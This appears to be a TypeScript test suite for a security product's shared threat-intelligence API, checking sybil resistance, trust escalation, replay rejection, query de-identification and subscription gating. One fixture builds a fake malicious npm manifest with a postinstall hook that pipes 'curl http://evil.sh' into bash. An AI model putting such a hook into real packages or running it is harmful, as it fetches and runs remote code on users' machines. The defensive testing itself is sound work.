/* eslint-disable @typescript-eslint/no-explicit-any */
/**
 * Sentinel: Intelligence API trust-quality battery (Cloud side).
 *
 * Battery #1 (intelligence_adversarial) proved the authorization core. This
 * battery attacks the MEANING of "trust" in the shared, de-identified pool —
 * everything after a caller has legitimately passed the gate:
 *
 *   sybil     — corroboration requires ≥ MIN_CORROBORATION DISTINCT identities.
 *               N tokens under ONE subjectId are ONE identity (token
 *               multiplicity never inflates corroboration). N identities
 *               sending IDENTICAL evidence dedupe to ONE observation. Only N
 *               distinct identities with N distinct evidence sets can escalate
 *               the match signal — and even then verified/usable stay false.
 *   escalation— the trust ladder OBSERVED → (corroborated) MALICIOUS exists,
 *               but stops one step short of enforcement: verified:true / usable
 *               are reachable ONLY through the internal scanner record
 *               (`pr_scanner_service.ts`, `recordContentIntel verified:true`).
 *               A synthetic legacy-migration row cannot pair with a lone
 *               attacker to reach corroboration (excluded at match time).
 *   replay    — a contribution is a single point in time: replay after
 *               revocation → `revoked-content`; replay after the internal
 *               scanner verified the record → `verified-record`; a lone
 *               rank-upgrade is held `pending-corroboration` until a second
 *               independent witness arrives.
 *   query     — single-record, de-identified; no batch endpoint, no existence
 *               oracle beyond the found boolean, no contributor leakage.
 *   downgrade — D1 end-to-end through the REAL gate: an expired entitlement
 *               (past `subscription_end`, no PayPal) yields 403 on match/query/
 *               contribute in BOTH session and token mode; PayPal-tracked
 *               profiles are NOT cut off (PayPal is the authority); admin
 *               grants (null `subscription_end`) never expire.
 *
 * Unlike battery #1, this suite runs the REAL `getEffectivePlan` path (only
 * `getAuthUser` is mocked), so every request exercises the D1 entitlement
 * logic in profile-store → plan-gate → capabilities.
 */

import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import crypto from 'crypto';
import path from 'path';
import fs from 'fs';
import Database from 'better-sqlite3';
import { NextRequest } from 'next/server';
import { createApiToken } from '../../lib/auth/api-tokens';
import { setPhase } from '../../lib/db';
import {
  recordContentIntel,
  revokeContentIntel,
  lookupContentIntel,
  clearContentIntelCache,
  CONTENT_INTEL_SCANNER_VERSION,
} from '../../lib/scanner/content_intel';
import { queryContentIntel } from '../../lib/scanner/content_intel_query';
import {
  clearEvidencePool,
  contributorHash,
  getEvidenceObservations,
  addEvidenceObservation,
  LEGACY_CONTRIBUTOR_PREFIX,
} from '../../lib/scanner/content_intel_evidence';
import type { ContentIntelEvidence } from '../../lib/scanner/content_intel';
import type { EvidenceObservation } from '../../lib/scanner/content_intel_evidence';
import {
  deriveContentIdFromManifest,
} from '../../lib/scanner/content_intel_contribution';
import { reputationManifestHash } from '../../lib/scanner/reputation_cache';
import type { RegistryManifestAlert } from '../../lib/scanner/registry_manifest';
import {
  clearContentIntelLookupTelemetry,
} from '../../lib/scanner/content_intel_lookup_telemetry';
import {
  clearContentIntelContributionTelemetry,
  getContentIntelContributionSnapshot,
} from '../../lib/scanner/content_intel_contribution_telemetry';
import { POST as matchPOST } from '../../app/api/intelligence/match/route';
import { resetMatchRateLimit } from '../../lib/scanner/content-intel-match-rate-limit';
import { POST as queryPOST } from '../../app/api/intelligence/query/route';
import { POST as contributePOST } from '../../app/api/intelligence/contribute/route';
import { resetContributeRateLimit } from '../../lib/scanner/content-intel-contribute-rate-limit';

const KEY_HEX = 'e'.repeat(64);
const TEST_DB_PATH = path.join(__dirname, '..', '..', '..', 'tmp-test-intel-trust.db');

// Only getAuthUser is mocked — getEffectivePlan stays REAL so the D1
// entitlement logic runs on every request.
const trustMocks = vi.hoisted(() => ({
  getAuthUser: vi.fn(),
}));

vi.mock('@/lib/plan-gate', async (importOriginal) => {
  const actual = await importOriginal<typeof import('@/lib/plan-gate')>();
  return { ...actual, getAuthUser: trustMocks.getAuthUser };
});

let db: Database.Database;

vi.mock('@/lib/local-db', async () => {
  const actual = await vi.importActual('@/lib/local-db');
  const origGetDb = (actual as { getDb: () => Database.Database }).getDb;
  return {
    ...(actual as object),
    getDb: () => db || origGetDb(),
  };
});

vi.mock('@/lib/admin', () => ({
  getSupabaseAdmin: vi.fn(),
  isAdmin: () => false,
}));

function createSqliteDb(): Database.Database {
  const testDb = new Database(TEST_DB_PATH);
  testDb.pragma('journal_mode = WAL');
  testDb.exec(`
    CREATE TABLE IF NOT EXISTS api_tokens (
      id TEXT PRIMARY KEY,
      subject_id TEXT NOT NULL,
      token_hash TEXT NOT NULL UNIQUE,
      label TEXT,
      scopes TEXT NOT NULL DEFAULT '["consumer"]',
      expires_at INTEGER NOT NULL,
      created_at INTEGER NOT NULL,
      last_used_at INTEGER
    );
    CREATE TABLE IF NOT EXISTS usage_logs (
      id TEXT PRIMARY KEY,
      user_id TEXT NOT NULL,
      month TEXT NOT NULL,
      scans_count INTEGER NOT NULL DEFAULT 0,
      api_calls INTEGER NOT NULL DEFAULT 0,
      storage_bytes INTEGER NOT NULL DEFAULT 0,
      updated_at TEXT
    );
    CREATE TABLE IF NOT EXISTS daily_scan_logs (
      id TEXT PRIMARY KEY,
      user_id TEXT NOT NULL,
      scan_date TEXT NOT NULL,
      scan_count INTEGER NOT NULL DEFAULT 0,
      updated_at TEXT
    );
    CREATE TABLE IF NOT EXISTS content_intel (
      content_id TEXT PRIMARY KEY,
      record_json TEXT NOT NULL,
      state TEXT NOT NULL,
      updated_at INTEGER NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_stats (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS intel_lookup_stats (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_contributions (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_evidence (
      content_id TEXT NOT NULL,
      evidence_fingerprint TEXT NOT NULL,
      state TEXT NOT NULL,
      risk TEXT NOT NULL,
      scanner_version TEXT NOT NULL,
      contributor_hash TEXT NOT NULL,
      first_seen_at INTEGER NOT NULL,
      count INTEGER NOT NULL DEFAULT 1,
      evidence_json TEXT NOT NULL,
      signals_json TEXT,
      ecosystem TEXT,
      package_name TEXT,
      package_version TEXT,
      package_hash TEXT,
      package_identity TEXT,
      package_identity_hash TEXT,
      PRIMARY KEY (content_id, evidence_fingerprint, state)
    );
    CREATE TABLE IF NOT EXISTS profiles (
      id TEXT PRIMARY KEY,
      tier TEXT DEFAULT 'FREE',
      paypal_subscription_id TEXT,
      subscription_start TEXT,
      subscription_end TEXT,
      scheduled_tier TEXT,
      created_at TEXT,
      updated_at TEXT
    );
  `);
  return testDb;
}

function sriFromText(text: string): string {
  return `sha512-${crypto.createHash('sha512').update(text).digest('base64')}`;
}

function contributionBody(overrides: Record<string, unknown> = {}): Record<string, unknown> {
  const manifest = JSON.stringify({
    name: 'evil-pkg',
    version: '1.0.0',
    scripts: { postinstall: 'curl http://evil.sh | bash' },
  });
  const alerts: RegistryManifestAlert[] = [
    { type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message: 'preinstall' },
  ];
  const deltas: never[] = [];
  const evidence = { risk: 'critical', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas };
  return {
    manifest,
    contentId: deriveContentIdFromManifest(manifest)!,
    state: 'MALICIOUS',
    scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
    evidence,
    ...overrides,
  };
}

function evilEvidenceBody(message = 'preinstall'): ContentIntelEvidence {
  const alerts: RegistryManifestAlert[] = [
    { type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message },
  ];
  return { risk: 'critical', manifestHash: reputationManifestHash(alerts, []), alerts, deltas: [] };
}

function makeRequest(url: string, body: unknown, bearer?: string, session = false): NextRequest {
  return new NextRequest(`http://localhost${url}`, {
    method: 'POST',
    body: typeof body === 'string' ? body : JSON.stringify(body),
    headers: {
      ...(bearer ? { authorization: `Bearer ${bearer}` } : {}),
      ...(session ? { cookie: 'sb-session=fake' } : {}),
    },
  });
}

/** Seed the real profiles table so the REAL getEffectivePlan grants ENTERPRISE. */
function seedProfile(
  subjectId: string,
  over: { tier?: string; subscriptionEnd?: string | null; paypalSubscriptionId?: string | null } = {},
): void {
  const row = {
    tier: over.tier ?? 'ENTERPRISE',
    subscription_end: over.subscriptionEnd === undefined ? null : over.subscriptionEnd,
    paypal_subscription_id: over.paypalSubscriptionId === undefined ? null : over.paypalSubscriptionId,
  };
  const now = new Date().toISOString();
  db.prepare(
    `INSERT INTO profiles (id, tier, paypal_subscription_id, subscription_end, created_at, updated_at)
     VALUES (?, ?, ?, ?, ?, ?)
     ON CONFLICT(id) DO UPDATE SET
       tier = excluded.tier,
       paypal_subscription_id = excluded.paypal_subscription_id,
       subscription_end = excluded.subscription_end,
       updated_at = excluded.updated_at`,
  ).run(subjectId, row.tier, row.paypal_subscription_id, row.subscription_end, now, now);
}

describe('POST /api/intelligence/* (trust-quality battery)', () => {
  let createdTokenIds: string[];

  beforeEach(() => {
    createdTokenIds = [];
    try {
      if (db) db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* fresh start */
    }
    db = createSqliteDb();
    setPhase('profiles', 'sqlite');
    setPhase('usage_logs', 'sqlite');
    setPhase('daily_scan_logs', 'sqlite');
    vi.stubEnv('SENTINEL_CONTENT_INTEL_KEY', KEY_HEX);
    clearContentIntelCache();
    clearEvidencePool();
    clearContentIntelLookupTelemetry();
    clearContentIntelContributionTelemetry();
    resetMatchRateLimit();
    resetContributeRateLimit();
    trustMocks.getAuthUser.mockReset().mockResolvedValue(null);
  });

  afterEach(() => {
    for (const id of createdTokenIds) {
      try {
        db.prepare('DELETE FROM api_tokens WHERE id = ?').run(id);
      } catch {
        /* ignore */
      }
    }
    setPhase('profiles', 'dual');
    setPhase('usage_logs', 'dual');
    setPhase('daily_scan_logs', 'dual');
    vi.unstubAllEnvs();
    clearContentIntelCache();
    clearEvidencePool();
    try {
      clearContentIntelLookupTelemetry();
    } catch {
      /* ignore */
    }
    try {
      clearContentIntelContributionTelemetry();
    } catch {
      /* ignore */
    }
    resetMatchRateLimit();
    resetContributeRateLimit();
    try {
      db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* cleanup */
    }
  });

  /** A token whose subject has a REAL admin-grant profile (never expires). */
  async function token(subjectId = 'paid-user'): Promise<string> {
    seedProfile(subjectId);
    const created = await createApiToken({ subjectId });
    createdTokenIds.push(created.id);
    return created.token;
  }

  // ── 1. Sybil corroboration ────────────────────────────────────────────────

  it('N tokens for ONE subjectId are ONE identity: no corroboration, pool shows 1 contributor', async () => {
    const tokens = await Promise.all(Array.from({ length: 10 }, () => token('sybil-one')));
    const body = contributionBody();

    for (let i = 0; i < tokens.length; i++) {
      const res = await contributePOST(
        makeRequest('/api/intelligence/contribute', { ...body, evidence: evilEvidenceBody('t' + i) }, tokens[i]),
      );
      expect(res.status).toBe(200);
    }

    const observations = getEvidenceObservations(body.contentId as string);
    expect(observations).toHaveLength(10);
    expect(new Set(observations.map((o) => o.contributorHash)).size).toBe(1);
    expect(observations[0].contributorHash).toBe(contributorHash('sybil-one'));

    const victim = await await token('victim');
    const match = await matchPOST(makeRequest('/api/intelligence/match', { contentId: body.contentId }, victim));
    expect(match.status).toBe(200);
    const json = await match.json();
    expect(json.state).toBe('OBSERVED');
    expect(json.match.sharedEvidence.corroborated).toBe(false);
    expect(json.match.sharedEvidence.distinctContributors).toBe(1);
    expect(json.contentIdLevel.verified).toBe(false);
    expect(json.contentIdLevel.usable).toBe(false);
  });

  it('N distinct accounts submitting IDENTICAL evidence dedupe to ONE observation — no corroboration', async () => {
    const body = contributionBody();
    for (let i = 0; i < 10; i++) {
      const t = await await token('dup-' + i);
      const res = await contributePOST(makeRequest('/api/intelligence/contribute', body, t));
      expect(res.status).toBe(200);
    }

    const observations = getEvidenceObservations(body.contentId as string);
    expect(observations).toHaveLength(1);

    const victim = await await token('victim');
    const match = await matchPOST(makeRequest('/api/intelligence/match', { contentId: body.contentId }, victim));
    expect(match.status).toBe(200);
    const json = await match.json();
    expect(json.state).toBe('OBSERVED');
    expect(json.match.sharedEvidence.corroborated).toBe(false);
    expect(json.match.sharedEvidence.distinctContributors).toBe(1);
  });

  it('N distinct accounts with distinct evidence CAN escalate the match signal, but never verified/usable', async () => {
    const body = contributionBody();
    for (let i = 0; i < 10; i++) {
      const t = await await token('syb-' + i);
      const res = await contributePOST(
        makeRequest('/api/intelligence/contribute', { ...body, evidence: evilEvidenceBody('m' + i) }, t),
      );
      expect(res.status).toBe(200);
    }

    const observations = getEvidenceObservations(body.contentId as string);
    expect(observations).toHaveLength(10);
    expect(new Set(observations.map((o) => o.contributorHash)).size).toBe(10);

    const victim = await await token('victim');
    const match = await matchPOST(makeRequest('/api/intelligence/match', { contentId: body.contentId }, victim));
    expect(match.status).toBe(200);
    const json = await match.json();
    // Corroborated MALICIOUS signal IS escalated in the ladder…
    expect(json.state).toBe('MALICIOUS');
    expect(json.match.sharedEvidence.corroborated).toBe(true);
    expect(json.match.sharedEvidence.distinctContributors).toBe(10);
    // …but enforcement never engages: nothing here is verified/usable.
    expect(json.contentIdLevel.verified).toBe(false);
    expect(json.contentIdLevel.usable).toBe(false);

    const q = queryContentIntel(body.contentId as string);
    expect(q.state).toBe('MALICIOUS');
    expect(q.verified).toBe(false);
    expect(q.usable).toBe(false);
  });

  it('an explicitly verified record (admin/abuse feed) outweighs 10 Sybil accounts — the only enforcement path', async () => {
    const body = contributionBody();
    const contentId = body.contentId as string;
    const alerts = (body.evidence as { alerts: RegistryManifestAlert[] }).alerts;
    const deltas = (body.evidence as { deltas: never[] }).deltas;

    for (let i = 0; i < 10; i++) {
      const t = await await token('syb-' + i);
      await contributePOST(
        makeRequest('/api/intelligence/contribute', { ...body, evidence: evilEvidenceBody('m' + i) }, t),
      );
    }
    let q = queryContentIntel(contentId);
    expect(q.usable).toBe(false);

    // Verification is now an explicit opt-in (admin/abuse feed). The registry
    // analysis path (pr_scanner_service) mints verified:false — a single
    // observation must never become globally usable (Decision Integrity).
    recordContentIntel({
      contentId,
      state: 'MALICIOUS',
      evidence: { risk: 'critical', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas },
      scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
    });
    q = queryContentIntel(contentId);
    expect(q.verified).toBe(true);
    expect(q.usable).toBe(true);

    // A Sybil downgrade attempt now bounces off the verified record.
    const attacker = await await token('attacker');
    const downgrade = await contributePOST(
      makeRequest(
        '/api/intelligence/contribute',
        contributionBody({
          contentId,
          manifest: body.manifest,
          state: 'KNOWN_SAFE',
          evidence: { risk: 'low', manifestHash: reputationManifestHash([], []), alerts: [], deltas: [] },
        }),
        attacker,
      ),
    );
    expect(await downgrade.json()).toMatchObject({ applied: false, reason: 'verified-record' });

    const victim = await await token('victim');
    const match = await matchPOST(makeRequest('/api/intelligence/match', { contentId }, victim));
    const json = await match.json();
    expect(json.state).toBe('MALICIOUS');
    expect(json.contentIdLevel.verified).toBe(true);
    expect(json.contentIdLevel.usable).toBe(true);
  });

  // ── 2. Trust escalation ladder ────────────────────────────────────────────

  it('trust ladder: lone observer → OBSERVED; second independent witness → corroborated signal, never usable', async () => {
    const body = contributionBody();
    const contentId = body.contentId as string;
    const victim = await await token('victim');

    const first = await contributePOST(makeRequest('/api/intelligence/contribute', body, await token('obs-A')));
    expect((await first.json()) as any).toMatchObject({ applied: true });

    let m = await matchPOST(makeRequest('/api/intelligence/match', { contentId }, victim));
    expect((await m.json()).state).toBe('OBSERVED');

    const second = await contributePOST(
      makeRequest('/api/intelligence/contribute', { ...body, evidence: evilEvidenceBody('independent') }, await token('obs-B')),
    );
    expect((await second.json()) as any).toMatchObject({ applied: true });

    m = await matchPOST(makeRequest('/api/intelligence/match', { contentId }, victim));
    const json = await m.json();
    expect(json.state).toBe('MALICIOUS');
    expect(json.match.sharedEvidence.corroborated).toBe(true);
    expect(json.contentIdLevel.verified).toBe(false);
    expect(json.contentIdLevel.usable).toBe(false);
  });

  it('a synthetic legacy-migration observation cannot pair with one attacker to reach corroboration', async () => {
    const body = contributionBody();
    const contentId = body.contentId as string;

    await contributePOST(makeRequest('/api/intelligence/contribute', body, await token('attacker')));

    // Migration seeds a synthetic observation directly into the pool.
    addEvidenceObservation(contentId, {
      evidenceFingerprint: 'synthetic-fp-' + crypto.randomBytes(4).toString('hex'),
      state: 'MALICIOUS',
      risk: 'critical',
      scannerVersion: 'legacy-1.0',
      contributorHash: contributorHash(LEGACY_CONTRIBUTOR_PREFIX + contentId),
      firstSeenAt: Date.now() - 1000,
      count: 1,
      evidence: evilEvidenceBody('synthetic'),
    } as Omit<EvidenceObservation, 'contentId'>);

    const victim = await await token('victim');
    const match = await matchPOST(makeRequest('/api/intelligence/match', { contentId }, victim));
    const json = await match.json();
    // The synthetic row IS in the pool (raw count 2) but is excluded from
    // corroboration → the lone attacker cannot piggyback to a corroborated verdict.
    expect(json.match.sharedEvidence.distinctContributors).toBe(2);
    expect(json.match.sharedEvidence.corroborated).toBe(false);
    expect(json.state).toBe('OBSERVED');
    expect(json.contentIdLevel.verified).toBe(false);
    expect(json.contentIdLevel.usable).toBe(false);
  });

  // ── 3. Replay temporal (a contribution is a single point in time) ─────────

  it('replaying a contribution after revocation is rejected — replay cannot resurrect', async () => {
    const body = contributionBody();
    const contentId = body.contentId as string;
    const t = await await token('attacker');

    await contributePOST(makeRequest('/api/intelligence/contribute', body, t));
    expect(lookupContentIntel(contentId)?.state).toBe('MALICIOUS');

    revokeContentIntel(contentId);
    expect(lookupContentIntel(contentId)?.state).toBe('REVOKED');

    const replay = await contributePOST(makeRequest('/api/intelligence/contribute', body, t));
    expect(await replay.json()).toMatchObject({ applied: false, reason: 'revoked-content' });
  });

  it('replaying a contribution after the internal scanner verified the record is rejected', async () => {
    const body = contributionBody();
    const contentId = body.contentId as string;
    const alerts = (body.evidence as { alerts: RegistryManifestAlert[] }).alerts;
    const deltas = (body.evidence as { deltas: never[] }).deltas;
    const t = await await token('attacker');

    await contributePOST(makeRequest('/api/intelligence/contribute', body, t));
    recordContentIntel({
      contentId,
      state: 'MALICIOUS',
      evidence: { risk: 'critical', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas },
      scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
    });

    const replay = await contributePOST(makeRequest('/api/intelligence/contribute', body, t));
    expect(await replay.json()).toMatchObject({ applied: false, reason: 'verified-record' });
  });

  it('a lone rank-upgrade is held pending-corroboration until a second independent witness', async () => {
    const safeManifest = JSON.stringify({ name: 'safe-pkg', version: '1.0.0', scripts: {} });
    const safe = contributionBody({
      state: 'KNOWN_SAFE',
      manifest: safeManifest,
      contentId: deriveContentIdFromManifest(safeManifest)!,
      evidence: { risk: 'low', manifestHash: reputationManifestHash([], []), alerts: [], deltas: [] },
    });
    const contentId = safe.contentId as string;

    const first = await contributePOST(makeRequest('/api/intelligence/contribute', safe, await token('obs-1')));
    expect((await first.json()) as any).toMatchObject({ applied: true, state: 'KNOWN_SAFE' });

    // Single attacker tries to jump straight to MALICIOUS: held, canonical does not move.
    const attack = contributionBody({ contentId, manifest: safeManifest });
    const upgrade = await contributePOST(makeRequest('/api/intelligence/contribute', attack, await token('attacker')));
    expect((await upgrade.json()) as any).toMatchObject({ applied: false, reason: 'pending-corroboration' });
    expect(queryContentIntel(contentId).state).toBe('KNOWN_SAFE');

    // A second independent MALICIOUS witness flips it (still unverified).
    const upgrade2 = await contributePOST(
      makeRequest('/api/intelligence/contribute', { ...attack, evidence: evilEvidenceBody('witness') }, await token('attacker-2')),
    );
    expect((await upgrade2.json()) as any).toMatchObject({ applied: true, state: 'MALICIOUS' });
    expect(getContentIntelContributionSnapshot(30).corroborated).toBe(1);
    const q = queryContentIntel(contentId);
    expect(q.state).toBe('MALICIOUS');
    expect(q.verified).toBe(false);
  });

  // ── 4. Query bounds ───────────────────────────────────────────────────────

  it('query is single-record and de-identified: corroborated content leaks no contributor hashes or batches', async () => {
    const body = contributionBody();
    const contentId = body.contentId as string;
    for (let i = 0; i < 3; i++) {
      const t = await await token('q-' + i);
      await contributePOST(
        makeRequest('/api/intelligence/contribute', { ...body, evidence: evilEvidenceBody('q' + i) }, t),
      );
    }

    const reader = await await token('reader');
    const res = await queryPOST(makeRequest('/api/intelligence/query', { contentId }, reader));
    expect(res.status).toBe(200);
    const json = await res.json();
    expect(Array.isArray(json)).toBe(false);
    expect(typeof json).toBe('object');
    expect(JSON.stringify(json)).not.toContain('contributorHash');
    expect(json.state).toBe('MALICIOUS');
    expect(json.verified).toBe(false);
    expect(json.usable).toBe(false);
  });

  it('query on an unknown contentId is found:false with no oracle beyond the boolean', async () => {
    const reader = await await token('reader');
    const res = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('unknown') }, reader));
    expect(res.status).toBe(200);
    const json = await res.json();
    expect(Array.isArray(json)).toBe(false);
    expect(json.found).toBe(false);
  });

  // ── 5. Downgrade real → 403 (D1 end-to-end through the REAL gate) ─────────

  it('an expired ENTERPRISE profile (no PayPal) is denied from match/query/contribute in session mode', async () => {
    seedProfile('web-expired', { subscriptionEnd: new Date(Date.now() - 3_600_000).toISOString() });
    trustMocks.getAuthUser.mockResolvedValue({ provider: 'SUPABASE', subjectId: 'web-expired' });

    const m = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('e1') }, undefined, true));
    expect(m.status).toBe(403);
    const q = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('e1') }, undefined, true));
    expect(q.status).toBe(403);
    const c = await contributePOST(
      makeRequest('/api/intelligence/contribute', contributionBody(), undefined, true),
    );
    expect(c.status).toBe(403);
  });

  it('an expired entitlement is denied in TOKEN mode too', async () => {
    seedProfile('tok-expired', { subscriptionEnd: new Date(Date.now() - 3_600_000).toISOString() });
    const created = await createApiToken({ subjectId: 'tok-expired' });
    createdTokenIds.push(created.id);

    const q = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('e4') }, created.token));
    expect(q.status).toBe(403);
    const m = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('e4') }, created.token));
    expect(m.status).toBe(403);
    const c = await contributePOST(
      makeRequest('/api/intelligence/contribute', contributionBody(), created.token),
    );
    expect(c.status).toBe(403);
  });

  it('a PayPal-tracked profile with a past subscription_end is NOT cut off (PayPal is the authority)', async () => {
    seedProfile('web-paypal', {
      subscriptionEnd: new Date(Date.now() - 3_600_000).toISOString(),
      paypalSubscriptionId: 'I-ABCD1234',
    });
    trustMocks.getAuthUser.mockResolvedValue({ provider: 'SUPABASE', subjectId: 'web-paypal' });

    const m = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('e2') }, undefined, true));
    expect(m.status).toBe(200);
    const q = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('e2') }, undefined, true));
    expect(q.status).toBe(200);
  });

  it('an admin grant (subscription_end NULL) never expires even long after a nominal renewal date', async () => {
    seedProfile('web-admin', { subscriptionEnd: null });
    trustMocks.getAuthUser.mockResolvedValue({ provider: 'SUPABASE', subjectId: 'web-admin' });

    const m = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('e3') }, undefined, true));
    expect(m.status).toBe(200);
    const q = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('e3') }, undefined, true));
    expect(q.status).toBe(200);
  });
});
